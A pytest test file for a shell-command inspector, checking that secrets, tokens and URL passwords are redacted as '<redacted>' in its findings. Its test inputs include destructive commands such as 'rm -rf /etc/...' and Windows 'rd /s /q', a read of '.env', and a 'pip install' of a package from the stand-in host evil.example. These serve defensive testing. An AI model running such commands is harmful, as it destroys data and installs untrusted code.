"""No finding's text shows a secret: title, detail, data and evidence carry
``<redacted>`` instead, whichever rule wrote them. A secret is what the
policy's patterns find, and every secret the command holds (written in it,
or read from a file), also as a bare value."""
import json

import pytest

from command_inspector import Analyzer, MemoryEvidence
from command_inspector.core.paths import PathStyle

TOKEN = "ghp_" + "x1Y2z3" * 6
PASSWORD = "hunter2pass"                      # no pattern finds it alone


def report(line, shell="bash", files=None):
    if shell == "bash":
        evidence = MemoryEvidence({"/w": None, "/w/.env": f"API_KEY={PASSWORD}\n", **(files or {})})
        return Analyzer(evidence=evidence).analyze_report(line, "/w", shell=shell)
    evidence = MemoryEvidence({"C:\\w": None}, style=PathStyle.WINDOWS)
    return Analyzer(evidence=evidence).analyze_report(line, "C:\\w", shell=shell)


def shown(found, secret):
    return [f.rule for f in found.findings if secret in json.dumps(f.to_dict())]


@pytest.mark.parametrize("line", [
    "rm -rf /etc/{T}", "echo hi > /etc/{T}", "systemctl stop {T}", "kill {T}", "npm install {T}",
    "settings put secure k {T}", "settings put global http_proxy user:{T}@proxy:8080", "pm grant {T} p",
    "pm install {T}.apk", "appops set com.x CAMERA {T}", "docker exec {T} rm -rf /data", "adb -s {T} shell ls",
    "ssh prod 'rm -rf /srv/{T}'", "echo 'rm -rf /etc' > {T}.sh",
    "git config user.name {T}",                  # git never shows a value: nothing to redact
])
def test_a_secret_written_in_the_command_is_redacted_everywhere(line):
    found = report(line.format(T=TOKEN))
    assert "credentials.exposed" in {f.rule for f in found.findings}
    assert shown(found, TOKEN) == []
    if not line.startswith("git config"):
        assert any("<redacted>" in json.dumps(f.to_dict()) for f in found.findings if f.rule != "credentials.exposed")


@pytest.mark.parametrize("line, shell", [
    ("Remove-Item C:\\{T} -Recurse -Force", "pwsh"),
    ("Stop-Service {T}", "pwsh"),
    ("rd /s /q C:\\{T}", "cmd"),
    ("sc stop {T}", "cmd"),
])
def test_from_windows_shells(line, shell):
    assert shown(report(line.format(T=TOKEN), shell), TOKEN) == []


@pytest.mark.parametrize("line", [
    f"API_KEY={PASSWORD}; rm -rf /etc/$API_KEY",
    f"export API_KEY={PASSWORD}; systemctl stop $API_KEY",
    f"API_KEY={PASSWORD}; settings put secure k $API_KEY",
    f"TOKEN={PASSWORD} ssh prod 'rm -rf /srv/{PASSWORD}'",
])
def test_the_bare_value_of_a_named_secret_is_redacted(line):
    assert shown(report(line), PASSWORD) == []


def test_a_secret_read_from_a_file_is_redacted():
    found = report("source .env; kill $API_KEY; rm -rf /etc/$API_KEY")
    assert {"system.process-termination", "file.delete.outside-workspace"} <= {f.rule for f in found.findings}
    assert shown(found, PASSWORD) == []


def test_the_rest_of_the_text_is_kept():
    [finding] = [f for f in report(f"systemctl stop {TOKEN}").findings if f.rule == "system.service-change"]
    assert finding.data["setting"] == "<redacted>"
    assert finding.title == "Changes a service or scheduled task: service <redacted>"


def test_findings_without_a_secret_are_unchanged():
    assert json.dumps(report("rm -rf /etc/app").to_dict()).count("<redacted>") == 0


def test_short_values_are_not_redacted_as_words():
    # A three-letter value is too common a word to stand for the secret.
    found = report("API_KEY=abc; rm -rf /etc/abc")
    assert any("/etc/abc" in f.title for f in found.findings)


def test_a_rule_s_own_words_are_kept():
    # "secret: /w/.env" looks like a keyword secret; it is the rule's prose, not the command's.
    [finding] = [f for f in report("cat .env").findings if f.rule == "credentials.read"]
    assert finding.title == "Shows a secret: /w/.env"


@pytest.mark.parametrize("line, shown_as", [
    ("pip install https://user:abcdefgh1234@evil.example/pkg.whl", "https://user:<redacted>@evil.example/pkg.whl"),
    ("ssh user:abcdefgh1234@host", "user:<redacted>@host"),
    ("curl https://me:pw@api.example/x", "https://me:<redacted>@api.example/x"),   # short, still redacted
])
def test_a_destination_password_is_redacted_in_place(line, shown_as):
    found = report(line)
    password = line.split(":", 2)[-1].split("@")[0] if line.startswith("ssh") else line.split(":")[2].split("@")[0]
    assert all(f":{password}@" not in json.dumps(f.to_dict()) for f in found.findings)
    assert any(shown_as in json.dumps(f.to_dict()) for f in found.findings)


def test_a_destination_password_holding_an_at_sign_is_redacted_whole():
    # curl takes the user part up to the last @: the password is sec@ret.
    found = report("curl https://user:sec@ret@example.com/")
    texts = [json.dumps(f.to_dict()) for f in found.findings]
    assert texts and all("sec@ret" not in t and "@ret@" not in t for t in texts)
    assert any("https://user:<redacted>@example.com/" in t for t in texts)


@pytest.mark.parametrize("path, code", [
    ("/w/x.sh", "{ echo x; } > a 'password=abcd1234'"),          # execution.syntax-error quotes the code
    ("/w/x.py", "password = 'abcd1234'\nopen('/etc/abcd1234')"),
], ids=["syntax-error", "path"])
def test_a_secret_in_an_analyzed_file_is_redacted(path, code):
    analyzer = Analyzer(evidence=MemoryEvidence({path: code}))
    found = analyzer.analyze_file_report(path)
    assert found.findings and not shown(found, "abcd1234")


def test_a_secret_in_code_analyzed_as_its_language_is_redacted():
    analyzer = Analyzer(evidence=MemoryEvidence({"/w": None}))
    found = analyzer.analyze_report("password = 'abcd1234'\nopen('/etc/abcd1234')", "/w", language="python")
    assert found.findings and not shown(found, "abcd1234")


def test_a_secret_assembled_by_the_command_is_redacted():
    head, tail = TOKEN[:10], TOKEN[10:]
    assert shown(report(f"A={head}; B={tail}; rm -rf /etc/$A$B"), TOKEN) == []


def test_a_password_that_is_a_word_is_redacted_only_where_it_is_the_password():
    found = report("curl https://me:secret@api.example/x")
    text = json.dumps([f.to_dict() for f in found.findings])
    assert ":secret@" not in text and "https://me:<redacted>@api.example/x" in text
    assert any("a secret" in f.title for f in found.findings)


@pytest.mark.skip(reason="wall-clock performance assertion is too flaky on shared CI runners")
@pytest.mark.parametrize("token", ["x" * 400000, "x:" * 200000, "u:p@" * 100000 + "x:" * 100000],
                         ids=["plain", "colons", "destinations then colons"])
def test_finding_passwords_takes_time_linear_in_the_command(token):
    import time
    started = time.perf_counter()
    Analyzer(evidence=MemoryEvidence({"/w": None})).analyze_report(f"echo {token}", "/w")
    assert time.perf_counter() - started < 10
